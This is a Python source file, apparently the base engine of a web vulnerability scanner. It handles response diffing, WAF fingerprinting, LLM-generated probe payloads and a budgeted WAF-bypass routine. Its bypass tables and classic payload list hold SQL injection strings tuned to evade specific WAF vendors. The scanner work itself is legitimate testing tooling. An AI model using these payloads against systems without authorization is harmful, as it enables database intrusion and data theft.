    #         （真名见上一行）——"注释引用不存在的守卫"本身就是假保证。
    requires_artifact: bool = False

    NORMAL_RESP_CACHE_TTL: int = 60

    def __init__(self, spa_detector: Optional[SpaFingerprintDetector] = None):
        self._waf_bypass_cache: Dict[str, List[str]] = {}
        self._payload_cache: Dict[str, List[Tuple[str, str]]] = {}
        self._cache_max_size = settings.engine_cache_max_size
        self._ai_generator = None
        self._enable_smart_waf = os.getenv("ENABLE_SMART_WAF_BYPASS", "false").lower() == "true"
        self._waf_bypass_tool = None
        self._normal_resp_cache: Dict[str, Tuple[Tuple[int, str, Dict], float]] = {}
        self._normal_resp_lock = asyncio.Lock()
        self.spa_detector = spa_detector  # SPA检测器
        self.reflective_validator = ReflectiveValidator()  # 反射验证器

    def _normalize_response(self, text: str) -> str:
        if not text:
            return ""
        # P1-15c：超大响应直接跳过归一化。这里多条正则含"无界量词 + 后续字面量"
        # （如 `[a-zA-Z0-9-_]+\.(css|js)\?v=`），在 MB 级文本上是 O(n²) 回溯
        # ——实测 1MB 纯填充响应把扫描挂死数分钟（test_nosql_no_fp_on_1mb_padding）。
        # 动态 token 只影响中小页面差异判定，大页直接跳过（后续词集合 Jaccard 仍生效）。
        if len(text) > _NORMALIZE_MAX_CHARS:
            return text
        text = re.sub(r'["\']csrf_token["\']?\s*[:=]\s*["\'][a-zA-Z0-9]{16,}["\']', '', text)
        text = re.sub(r'["\']_token["\']?\s*[:=]\s*["\'][a-zA-Z0-9]{16,}["\']', '', text)
        text = re.sub(r'["\']authenticity_token["\']?\s*[:=]\s*["\'][a-zA-Z0-9]{16,}["\']', '', text)
        text = re.sub(r'["\']nonce["\']?\s*[:=]\s*["\'][a-zA-Z0-9]{8,}["\']', '', text)
        text = re.sub(r'["\']state["\']?\s*[:=]\s*["\'][a-zA-Z0-9]{8,}["\']', '', text)
        text = re.sub(r'\btimestamp["\']?\s*[:=]\s*\d{10,}', '', text)
        text = re.sub(r'\btime["\']?\s*[:=]\s*\d{10,}', '', text)
        text = re.sub(r'\bts["\']?\s*[:=]\s*\d{10,}', '', text)
        text = re.sub(r'"timestamp":\s*\d{13,}', '', text)
        text = re.sub(r'"ts":\s*\d{13,}', '', text)
        text = re.sub(r'"time":\s*\d{13,}', '', text)
        text = re.sub(r'"created_at":\s*\d{13,}', '', text)
        text = re.sub(r'"updated_at":\s*\d{13,}', '', text)
        text = re.sub(r'"expires_at":\s*\d{13,}', '', text)
        text = re.sub(r'[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}', '', text, flags=re.I)
        text = re.sub(r'\b[a-f0-9]{32,64}\b', '', text, flags=re.I)
        # P1-15c：这两条原本是 `[a-zA-Z0-9-_]+`（无界）→ MB 级文本 O(n²) 回溯。
        # 双重防护：①字面量前置快检（无 ".css?v=/".js?v=" 直接跳过）②量词设上界。
        if ".css?v=" in text or ".js?v=" in text:
            text = re.sub(r'[a-zA-Z0-9-_]{1,200}\.(css|js)\?v=[a-zA-Z0-9]+', '', text)
        if ".css?ver=" in text or ".js?ver=" in text:
            text = re.sub(r'[a-zA-Z0-9-_]{1,200}\.(css|js)\?ver=[a-zA-Z0-9]+', '', text)
        text = re.sub(r'\b_=\d{10,}', '', text)
        text = re.sub(r'\bnonce=\d{10,}', '', text)
        text = re.sub(r'\brandom=\d{10,}', '', text)
        return text

    def is_server_output(self, status, text) -> bool:
        """本次 `(status, text)` 是否为服务端真实输出（可作漏洞证据来源）。

        2026-10-18：注入类引擎的 evidence **必须**来自本次请求的响应体，
        且该响应体必须是服务端真实吐出的字节——仅凭"请求发出去了 / 目标可连 /
        返回 200"不得判定注入成立。传输层失败、去重、熔断、预算与护栏拦截
        都返回 status=0 + 哨兵串，那些串里含 127.0.0.1 / localhost 等 token，
        历史上被直接当成"响应内容"写进了 finding 的 evidence（反射型自证误报）。
        委托到模块级 is_server_output，各引擎统一口径。
        """
        return is_server_output(status, text)

    def strip_payload_reflection(self, text: str, *payloads: str) -> str:
        """移除响应中被回显的 payload 本身（原文/URL编码形态）。

        准确率修复：回显型目标（如 httpbin /get）会把注入参数原样回显到响应里，
        导致 A/B 两个响应"天然不同"（回显的 payload 文本不同），布尔盲注 A/B 验证
        由此产生大量误报。对比前先把各自响应中的 payload 剥掉，只比较剩余差异。
        """
        if not text:
            return text or ""
        cleaned = text
        for p in payloads:
            if not p:
                continue
            try:
                from html import escape as _html_escape
                from urllib.parse import quote, unquote

                # 回显形态穷举（漏一种就残留一份"天然差异"→ 幻影 diff 误报）：
                #   原文 / URL 编码 / 双重 URL 编码 / URL 解码 / HTML 实体转义
                # HTML 实体转义：绝大多数服务端渲染会把 <、>、'、"、& 转义后回显，
                # 原实现只剥原文与 URL 两种形态，转义回显会整体残留 → 回显型目标误报。
                # 长形态优先剥离，避免短形态先命中导致长形态残留。
                forms = [
                    quote(quote(p, safe=""), safe=""),
                    _html_escape(p, quote=True),
                    _html_escape(p, quote=False),
                    quote(p, safe=""),
                    unquote(p),
                    p,
                ]
                seen_forms = set()
                for form in forms:
                    if not form or form in seen_forms:
                        continue
                    seen_forms.add(form)
                    cleaned = cleaned.replace(form, "")
            except Exception:  # noqa: BLE001
                logger.debug("suppressed exception (engine audit)")
        return cleaned

    def has_response_diff(
        self,
        normal_resp: Tuple[int, str, Dict],
        attack_resp: Tuple[int, str, Dict],
        threshold: float = None
    ) -> Tuple[bool, float]:
        if threshold is None:
            threshold = self.ab_verify_threshold

        # 检测SPA状态，如果是SPA则降低判定阈值
        if hasattr(self, 'spa_detector') and self.spa_detector and self.spa_detector.get_spa_status():
            threshold = max(0.1, threshold * 0.3)  # SPA下降低判定阈值

        normal_status, normal_text = normal_resp[0], normal_resp[1]
        attack_status, attack_text = attack_resp[0], attack_resp[1]

        # 2026-10-18（纵深防御第二层）：**任一侧是框架控制面哨兵 ⇒ 判无差异**。
        # 上游引擎只做了 `status in (0,429)` 之类的单侧过滤，而哨兵正文
        # （"[REQUEST-DEDUPLICATED] 与近期请求完全相同，已跳过" 等 36~44 字节）
        # 与真实响应天然长度/词集合悬殊 ⇒ 一旦任一侧落到这里，比对只会得出
        # "响应长度异常变化 100%"，把**传输层失败**包装成"疑似注入"。
        # 这里只判定"没有可比的真实服务端输出"，不触碰任何阈值/判定口径，
        # 因此不会放宽任何真实漏洞的判定（两侧都是真实响应时行为完全不变）。
        if is_transport_sentinel(normal_status, normal_text):
            return False, 0.0
        if is_transport_sentinel(attack_status, attack_text):
            return False, 0.0

        # 2026-09-21（坏基线修复，纵深防御）：**基线为空/缺失时绝不产出 diff**。
        # 原实现只在 normal_status==200 时兜底，非 200 的空基线会算出
        # length_diff=|attack|/max(1,0)=巨大 ⇒ total_diff≈1.0 ⇒ 全站"疑似"误报
        # （历史上还被"请求失败伪造 (200,'',{})"的坏基线喂过一整轮）。
        # 基线不可用 = 没有可比对象 ⇒ 直接判无差异，交由引擎的其它真信号分支。
        if not str(normal_text or "").strip():
            return False, 0.0

        # 双方文本全空且状态码相同：无任何可比内容，直接判无差异。
        # （下方特例只覆盖 normal_status==200；302/500 等空响应组合会落入
        #   length_diff = 0/max(1,0) = 1.0 的假差异，导致 CMDi/NoSQL 等引擎
        #   对"端点本就返回空/重定向"的响应误报疑似。）
        if len(normal_text) == 0 and len(attack_text) == 0 and normal_status == attack_status:
            return False, 0.0

        # 2026-10-31（配套 `_baseline_no_server_bytes` 放行错误页基线）：**非 200 基线
        # 只在同类状态码之间才参与 diff**。
        # 背景：check-only 兜底曾把 5xx 报错页基线抹成 (0,"",{})，导致 SSI/EL 这类
        # "裸 GET 即 5xx 且正文含引擎特征串"的端点拿不到唯一证据源（结构性 FN）。
        # 放行错误页正文后，diff 侧必须同时收紧，否则"500 报错页 vs 200 攻击响应"
        # 会算出巨大 length_diff ⇒ 回到历史上那批"疑似"误报（本文件 L596 注释的同一事故）。
        # 判据只收紧不放宽：状态码不同 ⇒ 无差异；同状态码（含同为 500）仍正常比较，
        # 因此"注入让错误页内容变化"这类真实信号不受影响。
        if normal_status != 200 and attack_status != normal_status:
            return False, 0.0

        if normal_status == 200 and len(normal_text) == 0:
            if len(attack_text) == 0:
                return False, 0.0
            if len(attack_text) > 0 and attack_status == 200:
                return False, 0.0

        normal_clean = self._normalize_response(normal_text)
        attack_clean = self._normalize_response(attack_text)
        # Remove dynamic values that commonly vary between otherwise identical responses.
        dynamic_value_patterns = [
            r'(?i)(?:timestamp|created[_-]?at|updated[_-]?at|expires[_-]?at|nonce|token|csrf[_-]?token|session[_-]?id|request[_-]?id|trace[_-]?id|random|cache[_-]?bust)\s*["\']?\s*[:=]\s*["\']?[A-Za-z0-9._-]{6,}["\']?',
            r'(?i)(?:[?&](?:_|\w*(?:token|nonce|timestamp|random|cachebust))=)[A-Za-z0-9._%+-]{6,}',
        ]
        for pattern in dynamic_value_patterns:
            normal_clean = re.sub(pattern, '', normal_clean)
            attack_clean = re.sub(pattern, '', attack_clean)

        normal_len = max(1, len(normal_clean))
        attack_len = len(attack_clean)

        length_diff = abs(attack_len - normal_len) / normal_len

        content_diff = 0.0
        if normal_len > 50 and attack_len > 50:
            normal_words = set(normal_clean.split())
            attack_words = set(attack_clean.split())
            if normal_words and attack_words:
                intersection = normal_words & attack_words
                union = normal_words | attack_words
                if union:
                    content_diff = 1 - len(intersection) / len(union)
        elif normal_len > 0 or attack_len > 0:
            if (normal_len == 0) != (attack_len == 0):
                content_diff = 0.8
            else:
                # 短响应/长度悬殊：词集合 Jaccard 不可靠（短文本词少、易误判无差异），
                # 改用字符级 difflib 相似度，否则 "1 row: id=1" vs "2 rows returned"
                # 这类短差异会被漏判为无变化 → 布尔/报错型注入漏检。
                # P1-15c：difflib 是 O(n·m)，"1MB 基线 vs 短响应"会把扫描挂死
                # （对抗用例 test_nosql_no_fp_on_1mb_padding 实测无限挂起）→ 超长退化为词集合。
                if (len(normal_clean) > _DIFFLIB_MAX_CHARS
                        or len(attack_clean) > _DIFFLIB_MAX_CHARS):
                    _nw = set(normal_clean.split())
                    _aw = set(attack_clean.split())
                    _union = _nw | _aw
                    content_diff = (
                        1 - len(_nw & _aw) / len(_union) if _union else 0.0
                    )
                else:
                    ratio = difflib.SequenceMatcher(
                        None, normal_clean, attack_clean).ratio()
                    content_diff = 1.0 - ratio

        status_bonus = 0.05 if normal_status != attack_status else 0.0
        total_diff = min(1.0, length_diff * 0.35 + content_diff * 0.6 + status_bonus)

        return total_diff > threshold, total_diff

    async def _get_normal_response(
        self,
        url: str,
        session,
        force_refresh: bool = False
    ) -> Tuple[int, str, Dict]:
        async with self._normal_resp_lock:
            now = time.time()
            if url in self._normal_resp_cache and not force_refresh:
                cached_resp, timestamp = self._normal_resp_cache[url]
                if now - timestamp < self.NORMAL_RESP_CACHE_TTL:
                    return cached_resp

        try:
            resp = await async_get(url, session=session, timeout=10, no_retry=True)
            if isinstance(resp, tuple) and len(resp) >= 2:
                status = resp[0]
                text = resp[1] if resp[1] else ""
                headers = resp[2] if len(resp) > 2 else {}
                if status in (200, 301, 302, 307):
                    fresh = (status, text, headers)
                    async with self._normal_resp_lock:
                        self._normal_resp_cache[url] = (fresh, time.time())
                    return fresh
        except Exception as e:  # noqa: BLE001
            logger.debug(f"刷新正常响应失败: {e}")

        return (200, "", {})

    async def _ai_mutate_payload(self, error_msg: str, original_payload: str, param_name: str = "", waf_type: str = None) -> List[str]:
        try:
            from vulnclaw.ai.dispatcher import PayloadGenerator
            if self._ai_generator is None:
                self._ai_generator = PayloadGenerator()
            result = await self._ai_generator.generate(
                error_msg=error_msg,
                context=original_payload,
                param_name=param_name,
                waf_type=waf_type
            )
            if result and isinstance(result, list):
                payloads = []
                for item in result:
                    if isinstance(item, dict) and "payload" in item:
                        payloads.append(item["payload"])
                    elif isinstance(item, str):
                        payloads.append(item)
                unique = list(dict.fromkeys([original_payload] + payloads))
                return unique[:3]
        except Exception as e:  # noqa: BLE001
            logger.debug(f"AI Payload 生成失败: {e}")
        return [original_payload]

    async def _probe_payloads(
        self,
        url: str,
        param: str,
        context_hint: str = "",
        max_count: int = None,
        base_payloads: List[Tuple[str, str]] = None,
    ) -> List[Tuple[str, str]]:
        """AI 探针前置 + 固定 payload 兜底（"AI 层2"接线，2026-09-16）。

        背景：``_ai_probe``（AI 生成 2-3 个针对性探针）早已实现，但**全项目无任何调用点**
        —— 属"已定义但悬空"的能力。此处提供统一接线点，让引擎用一行即可获得
        "AI 优先探针"而无需感知 AI 是否存在。

        设计（顺序即成本模型）：
          1. **AI 探针排在最前**：低误报、能触发明显差异回显 → 利于"早命中早停"，
             对多数参数只需 1-3 个请求就能定性；
          2. **固定 payload 列表完整追加在探针之后，不替代**。
             理由（保守原则）：AI 探针只能提高"优先命中"的概率，**无法证明漏洞不存在**。
             若用探针替代固定列表，一旦 AI 判断失误就直接变成漏报，而
             "探针已覆盖固定列表能力"这一假设**从未被度量**。
             要真正收窄固定列表，应由命中率统计驱动 —— 参考项目已有的
             ``growth_shadow_mode`` 范式（先影子统计、有数据后再翻转开关）。
          3. 开关关闭 / 无参数 / 任何异常 → 返回**纯固定列表**（fail-open 到原行为，
             绝不因 AI 故障而少发 payload）。

        调用方约定：把返回值当普通 payload 列表遍历即可。
        """
        base_payloads = (
            list(base_payloads)
            if base_payloads is not None
            else self.get_payloads(param, max_count)
        )
        if not param or not settings.ai_probe_enabled:
            return base_payloads
        try:
            probes = await self._ai_probe(self.name, url, param, context_hint)
        except Exception as exc:  # noqa: BLE001
            logger.debug(f"[AI探针] {self.name} 生成失败，降级固定列表: {exc}")
            return base_payloads
        if not probes:
            return base_payloads
        ordered: List[Tuple[str, str]] = []
        seen = set()
        for probe_payload, probe_desc in probes.items():
            if probe_payload and probe_payload not in seen:
                seen.add(probe_payload)
                ordered.append((probe_payload, f"[AI探针] {probe_desc}"))
        ai_count = len(ordered)
        for item in base_payloads:
            if item[0] not in seen:
                seen.add(item[0])
                ordered.append(item)
        logger.debug(
            f"[AI探针] {self.name}/{param}: AI 前置 {ai_count} 条，"
            f"固定列表 {len(base_payloads)} 条完整保留（共 {len(ordered)}）"
        )
        return ordered

    @abstractmethod
    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        pass

    async def scan(self, target: str, session, **kwargs) -> List[Dict]:
        return []

    def get_payloads(self, param: str = None, max_count: int = None) -> List[Tuple[str, str]]:
        if max_count is None:
            max_count = self.max_payloads

        cache_key = f"{param or 'default'}_{max_count}"
        if cache_key in self._payload_cache:
            return self._payload_cache[cache_key]

        payloads = self.payloads.copy()

        if param and param.lower() in self.priority_params:
            result = payloads[:max_count]
        else:
            half = max(3, len(payloads) // 2)
            # ⚠️ 2026-10-09 修缺陷 I：`max_payloads = None` 是**合法的哨兵值**
            #   （= 不截断、取全量；`net_ssrf_engines.py:59` 就是这么设的，
            #    注释写明"勿再改小，会切掉端口扫描段"）。
            #   但两条分支对它的**容忍度不一致**：
            #     上一行 `payloads[:None]` 合法（= 全部）
            #     本行 `min(half, None)` 在 Python 3 ⇒ **TypeError**
            #   ⇒ 任何**不在 priority_params 里**的参数（乃至不传参数）都会直接崩。
            #   而缺陷 E（异常被吞成 `[]`）把它捂住 ⇒ negative case 判"健康" ⇒ 假绿。
            #   修法：None 视为"无上限" —— 与上一行口径统一。
            result = payloads[:half] if max_count is None else payloads[:min(half, max_count)]
            if param and self.priority_params:
                for item in payloads:
                    desc = item[-1]
                    if any(kw in str(desc).lower() for kw in self.priority_params):
                        if item not in result:
                            result.append(item)

        if len(self._payload_cache) >= self._cache_max_size:
            oldest_key = next(iter(self._payload_cache))
            del self._payload_cache[oldest_key]
        self._payload_cache[cache_key] = result
        return result

    def reorder_payloads_by_param(self, param: str, max_count: int = None) -> List[Tuple[str, str]]:
        payloads = self.get_payloads(param, max_count)
        if not param:
            return payloads

        param_lower = param.lower()
        matched = []
        unmatched = []
        for item in payloads:
            p = item[0]
            desc = item[-1]
            if param_lower in str(p).lower() or param_lower in str(desc).lower():
                matched.append(item)
            else:
                unmatched.append(item)
        return matched + unmatched

    def is_param_relevant(self, param: str) -> bool:
        return True

    def get_priority_score(self, param: str) -> int:
        param_lower = param.lower()
        for i, p in enumerate(self.priority_params):
            if p in param_lower:
                return len(self.priority_params) - i
        return 0

    def is_boolean_param(self, param_value: str) -> bool:
        if not param_value:
            return False
        return param_value.lower() in ['true', 'false', '0', '1', 'yes', 'no']

    async def detect_waf(self, resp_text: str, headers=None) -> Optional[str]:
        """检测响应是否来自 WAF（返回 WAF 名称或 None）。

        ⚠️ 2026-11-02 审计修正（关键）：新增可选 `headers` 参数。

        为什么必须加（审计发现的真实缺陷）：签名表里有一批条目**本身就是响应头名**
        （`cf-ray` / `x-amzn-RequestId` / `X-Akamai-Transformed` / `X-Iinfo` /
        `X-Sucuri-ID` / `X-Varnish` …）。旧实现只把 `resp_text`（正文）拿来做子串匹配
        ⇒ **这些头名永远匹配不到正文**（除非正文恰好把响应头打印出来）。
        实测后果：Sucuri / Imperva / Akamai 这批**只靠响应头**自报家门的 WAF
        全部漏检（2026-11-02 真实形态对照里 Sucuri 403 页就是典型）。

        另一个并存的死代码：`core/utils.py:4357 detect_waf(headers, body)` 签名是对的
        （确实吃 headers），但全仓**0 个调用点** —— 它是"声明了但没接线"的又一例。
        ⇒ 正确做法是**把 headers 接到真正在用的这个方法上**（而不是给死代码找调用点）。

        向后兼容：`headers` 可选；不传时行为与旧实现**逐字节一致**（只扫正文）。
        """
        if not resp_text or not isinstance(resp_text, str):
            # 正文为空时仍有意义：有些 WAF 会在空正文 + 特征响应头上自报家门
            if not headers:
                return None
            return self._detect_waf_sync("", headers=headers)

        # ============================================================
        # 瓶颈4：WAF 签名匹配是纯字符串遍历（30+ WAF × 平均 2~3 条签名），
        #   - 响应文本 > 64KB → 单次 substring 扫描会阻塞事件循环 ~10ms；
        #   - 并发 10 条请求 + 每请求 20 payload = 200 次 → 累积 2s。
        # 策略：text 较长或 payload 场景下，把纯字符串工作扔进 to_thread。
        # ============================================================
        if len(resp_text) >= 20_000:
            return await asyncio.to_thread(self._detect_waf_sync, resp_text, headers)
        return self._detect_waf_sync(resp_text, headers=headers)

    def _detect_waf_sync(self, resp_text: str, headers=None) -> Optional[str]:
        """同步 WAF 签名匹配（两阶段，头指纹优先于正文措辞）。

        ⚠️ 2026-11-02 审计修正（真实缺陷）：旧实现把 `headers` 和正文**拼成一个
        字符串**然后按 `waf_signatures` 的**字典遍历顺序**取第一个命中。后果：

          · `akamai` 的签名里有 `Access Denied`（泛化度极高的**正文措辞**），
            而它在字典里排在 `sucuri` 之前 ⇒ 只要目标返回一句 "Access Denied"，
            **哪怕响应头明确写着 `X-Sucuri-ID`（Sucuri 自报家门）**，
            也会被判成 akamai（实测：`{'X-Sucuri-ID': '999'}` +
            `Access Denied` 正文 ⇒ 返回 `akamai`，应为 `sucuri`）。
          · `f5_bigip` 的签名 `F5` 在 `imperva`/`sucuri` 之前，同理可能抢先命中
            （`F5` 只有两个字符，在任意正文里都可能作为子串出现 —— 这是最弱的签名之一）。

        ⇒ 修法：**分两阶段**，且头指纹优先级绝对高于正文措辞：

          阶段 1 · 只扫响应头（键+值）。头是**边缘设备自己注入**的，应用层几乎
                   不可能伪造出"看起来像某家 WAF"的整套头 ⇒ 这是**最强证据**。
          阶段 2 · 只扫正文。正文措辞可被任意页面抄写 ⇒ **弱证据**，
                   只在没有任何头指纹时才用它下结论。

        这样 `X-Sucuri-ID` + "Access Denied" 会正确判成 `sucuri`（阶段 1 先命中），
        而纯正文 "Access Denied"（无任何头）仍判 `akamai`（阶段 2，保持旧行为）。

        为什么不干脆删掉弱签名（`F5` / `Access Denied`）：它们在真实的老式 WAF
        上确实出现过，删掉会造成漏检。**降级到阶段 2 而非删除**才是正确处置。
        """
        waf_signatures = {
            "cloudflare": ["cf-ray", "__cfduid", "cf_clearance", "Cloudflare", "Cloudflare Ray ID"],
            "aws_waf": ["x-amzn-RequestId", "AWS WAF", "Request blocked"],
            "modsecurity": ["ModSecurity", "www.modsecurity.org", "mod_security"],
            "akamai": ["X-Akamai-Transformed", "Akamai", "Access Denied"],
            "f5_bigip": ["X-Cnection", "X-F5-Client-IP", "BigIP", "F5"],
            "imperva": ["X-Iinfo", "Imperva", "Incapsula"],
            "sucuri": ["X-Sucuri-ID", "Sucuri"],
            "wordfence": ["Wordfence", "Generated by Wordfence"],
            "barracuda": ["X-Barracuda", "Barracuda"],
            "fortinet": ["X-Fortinet", "Fortinet"],
            "paloalto": ["X-Pan", "Palo Alto"],
            "radware": ["X-Radware", "Radware"],
            "citrix": ["X-Citrix", "Citrix"],
            "ddos_guard": ["X-DDOS-Guard", "DDOS-Guard"],
            "stackpath": ["X-StackPath", "StackPath"],
            "fastly": ["X-Served-By", "X-Cache", "Fastly"],
            "azure_waf": ["X-Msedge-Ref", "Azure", "Azure WAF"],
            "gcp_waf": ["X-GCP", "Google Cloud"],
            "aliyun_waf": ["X-Aliyun", "Aliyun", "Aliyun WAF"],
            "tencent_waf": ["X-Tencent", "Tencent"],
            "aws_cloudfront": ["X-Amz-Cf-Id", "CloudFront"],
        }

        # ============================================================
        # 阶段 1 · 只扫**响应头**（最强证据：边缘设备自己注入，应用难以伪造）
        # ============================================================
        if headers:
            try:
                _hdr_text = str(dict(headers)).lower()
            except Exception:  # noqa: BLE001 - 头对象异常不得影响 WAF 检测
                _hdr_text = ""
                audit_suppressed()
            if _hdr_text:
                for waf_name, signatures in waf_signatures.items():
                    for sig in signatures:
                        if sig.lower() in _hdr_text:
                            return waf_name

        # ============================================================
        # 阶段 2 · 只扫**正文**（弱证据：措辞可被任意页面抄写）
        # 保留阶段 1 未命中时的旧行为，避免漏检老式 WAF。
        # ============================================================
        resp_lower = str(resp_text or "").lower()
        for waf_name, signatures in waf_signatures.items():
            for sig in signatures:
                if _body_signature_hits(resp_lower, sig):
                    return waf_name
        return None

    async def _ai_probe(
        self,
        engine: str,
        url: str,
        param: str,
        context_hint: str = "",
    ) -> Dict[str, str]:
        """P6-3/AI 层2：AI 探针决策——为当前参数生成 2-3 个针对性探针 payload。

        由子引擎 check() 在固定 payload 列表前可选调用（发送前短路：payload 为空则
        跳过该组、避免无意义打点）。任何失败返回空表，调用方降级回原固定 payload。

        注意：本方法只生成 payload 文本，并不负责发送——发送仍由引擎原有链路完成，
        AI 仅做「该测什么」的决策（探针清单），规避固定列表的盲区。
        """
        if not settings.ai_probe_enabled:
            return {}
        from typing import Dict as _Dict
        engine_desc = getattr(self, "description", "") or ""
        if not param:
            return {}
        try:
            from vulnclaw.ai.core import get_llm_client
            client = get_llm_client()
        except Exception:  # noqa: BLE001
            return {}
        # T12: 收口到注册表（probe.generate），逐字保留、只换引用；失败回退内嵌原文。
        from vulnclaw.ai.prompt_registry import render_or_fallback as _rof

        prompt = _rof(
            "probe.generate",
            "你是渗透测试专家。为以下场景生成 3 个简洁的漏洞探针 payload（JSON 数组）。\n"
            "\n"
            "引擎: {engine} - {engine_desc}\n"
            "目标URL: {url}\n"
            "参数名: {param}\n"
            "上下文提示: {context_hint}\n"
            "\n"
            "要求：\n"
            "- 探针只用于判断\"该参数是否可能存在该类型漏洞\"，不是完整 exploit\n"
            "- 优先无破坏性、低误报、能触发明显差异回显的探针\n"
            "- 单条 payload 不含换行，不做 URL 编码（调用方统一编码）\n"
            "- 只输出JSON数组: [[\"payload1\", \"用途\"], [\"payload2\", \"用途\"], [\"payload3\", \"用途\"]]\n"
            "- 若该参数与引擎类型明显无关，输出 []",
            engine=engine,
            engine_desc=engine_desc[:80],
            url=url[:200],
            param=param,
            context_hint=context_hint or '未知',
        )
        try:
            result = await asyncio.wait_for(
                client.ask(
                    prompt,
                    system="只输出JSON数组，不要任何其他文字。",
                    temperature=0.2, max_tokens=400, task_type="probe",
                    force_json=True,
                ),
                timeout=6.0,
            )
            import json as _json
            text = result if isinstance(result, str) else str(result)
            data = _json.loads(text.strip().lstrip("```json").rstrip("```").strip())
            probes: _Dict[str, str] = {}
            if isinstance(data, list):
                for item in data[:3]:
                    if isinstance(item, list) and len(item) >= 1:
                        probes[str(item[0])] = str(item[1]) if len(item) >= 2 else "AI探针"
                    elif isinstance(item, str):
                        probes[item] = "AI探针"
            return probes
        except Exception:  # noqa: BLE001
            return {}

    def get_waf_bypass_payloads(self, waf_type: str) -> List[str]:
        if waf_type in self._waf_bypass_cache:
            return self._waf_bypass_cache[waf_type]

        bypass_map = {
            "cloudflare": [
                "1' OR '1'='1'/*", "1' OR '1'='1'#", "1' OR '1'='1'-- -",
                "1'/**/OR/**/'1'='1", "1'%20OR%20'1'='1",
            ],
            "aws_waf": [
                "1' OR '1'='1'/**/", "1' OR 1=1/**/",
                "1' UNION/**/SELECT NULL-- -", "1'%0AOR%0A'1'='1",
            ],
            "modsecurity": [
                "1' OR '1'='1'%00", "1' OR 1=1%00",
                "1' UNION SELECT NULL%00", "1'/**/OR/**/'1'='1",
            ],
            "akamai": [
                "1' OR '1'='1'/*!*/", "1' OR 1=1/*!*/",
                "1' UNION SELECT NULL/*!*/", "1'%09OR%09'1'='1",
            ],
            "f5_bigip": [
                "1' OR '1'='1'--", "1' OR 1=1--",
                "1' UNION SELECT NULL--", "1'%23OR%23'1'='1",
            ],
            "aliyun_waf": [
                "1' OR '1'='1'/**/", "1' OR '1'='1' and 1=1",
                "1' UNION SELECT NULL,version()--",
            ],
            "tencent_waf": [
                "1' OR '1'='1'/*", "1' OR '1'='1'-- -",
                "1' AND 1=1 AND '1'='1",
            ],
        }

        payloads = bypass_map.get(waf_type, bypass_map.get("modsecurity", []))
        self._waf_bypass_cache[waf_type] = payloads
        return payloads

    async def try_waf_bypass(
        self,
        url: str,
        param: str,
        original_payload: str,
        parsed_query: str,
        session,
        waf_type: str,
        normal_resp: Tuple[int, str, Dict]
    ) -> Optional[Dict]:
        """P1-15b：同参数只真正尝试一次绕过（失败结果按 TTL 记忆）。

        引擎在 payload 循环里逐条调用本方法；若每次都跑完整绕过链，
        "一律 403"的硬拦截目标会把请求量放大一个数量级（实测单参数 135+ 请求）。
        这里对 (url, param) 记忆失败结果：重复调用零请求直接返回 None。
        """
        failed = getattr(self, "_waf_bypass_failed", None)
        if failed is None:
            failed = self._waf_bypass_failed = {}
        _key = (url, param)
        _ts = failed.get(_key)
        if _ts is not None and (time.time() - _ts) < _WAF_BYPASS_FAILED_TTL:
            logger.debug(f"[WAF] {param} 绕过已在 {(time.time()-_ts):.0f}s 前失败，跳过重复尝试")
            return None

        result = await self._try_waf_bypass_inner(
            url, param, original_payload, parsed_query, session, waf_type, normal_resp)
        if result is None:
            failed[_key] = time.time()
            # 防无界增长：条目过多时清掉最老的一半（字典保序）
            if len(failed) > 512:
                for _k in list(failed)[:256]:
                    failed.pop(_k, None)
        return result

    async def _try_waf_bypass_inner(
        self,
        url: str,
        param: str,
        original_payload: str,
        parsed_query: str,
        session,
        waf_type: str,
        normal_resp: Tuple[int, str, Dict]
    ) -> Optional[Dict]:
        # 全局 WAF 绕过开关
        if not settings.enable_waf_bypass:
            return None

        from vulnclaw.core.scanner import safe_request
        from vulnclaw.engines.auxiliary_engines import WAFBypass

        if self._waf_bypass_tool is None:
            self._waf_bypass_tool = WAFBypass()

        # P1-15b：WAF 绕过必须有界（请求数 + 墙钟）。
        # 绕过链是「经典签名确认 → 静态绕过 → 本地变异 → AI 生成」四段，
        # 每段都可能发十几个请求；对"一律 403 的硬拦截目标"会退化为无界放大
        # （对抗性测试请求预算被击穿，且 AI 段无网络时会长时间挂起）。
        budget_left = int(settings.waf_bypass_max_requests or 8)
        deadline = time.monotonic() + float(
            settings.waf_bypass_max_seconds or 15)
        # 子步骤（_verify_waf_bypass_success）通过 _waf_bypass_take() 共用这份预算
        self._waf_bypass_budget = {"left": budget_left, "deadline": deadline}

        def _exhausted() -> bool:
            b = self._waf_bypass_budget
            return b["left"] <= 0 or time.monotonic() >= b["deadline"]

        def _spend() -> None:
            self._waf_bypass_budget["left"] -= 1

        # 第一阶段：测试经典签名payload是否被拦截
        classic_payloads = [
            "' OR '1'='1--",
            "' OR '1'='1#",
            "admin'--",
            "admin'#",
            "1' OR '1'='1",
            "1' OR '1'='1#",
            "1' OR '1'='1--",
            "1' OR '1'='1#",
            "1' OR '1'='1--",
            "1' OR '1'='1#",
        ]
        
        waf_blocked = False
        _no_resp = 0
        for classic_payload in classic_payloads:
            if _exhausted():
                logger.info("🧠 WAF 绕过终止：预算耗尽（第一阶段未完成）")
                return None
            try:
                _spend()
                test_url = build_attack_url(url, param, classic_payload, parsed_query)
                resp = await safe_request(test_url, session, method="GET", timeout=30, no_retry=True)
                if resp is None:
                    # P1-15b：拿不到响应（被限流/封禁/连接失败）→ 无法判定是否被 WAF
                    # 拦截；连续两次即放弃，不再把预算耗在空转上。
                    _no_resp += 1
                    if _no_resp >= 2:
                        logger.debug("WAF 绕过放弃：目标无响应（限流/封禁），跳过绕过")
                        return None
                    continue
                
                attack_status, attack_text = resp[0], resp[1]
                
                # 检查是否被WAF拦截（403或特定拦截页面）
                if attack_status == 403 or (attack_status == 200 and await self._is_waf_block_page(attack_text)):
                    waf_blocked = True
                    break
            except Exception:  # noqa: BLE001
                continue
        
        # 如果经典payload未被拦截，直接退出（不是真正的WAF）
        if not waf_blocked:
            logger.info(f"⚠️ WAF {waf_type} 未拦截经典签名，跳过绕过测试")
            return None

        logger.info(f"🧠 专项 WAF 绕过启动: {waf_type}")

        bypass_payloads = self._waf_bypass_tool.get_all_bypasses(original_payload, waf_type)
        bypass_payloads = [p for p in bypass_payloads if p != original_payload][:10]
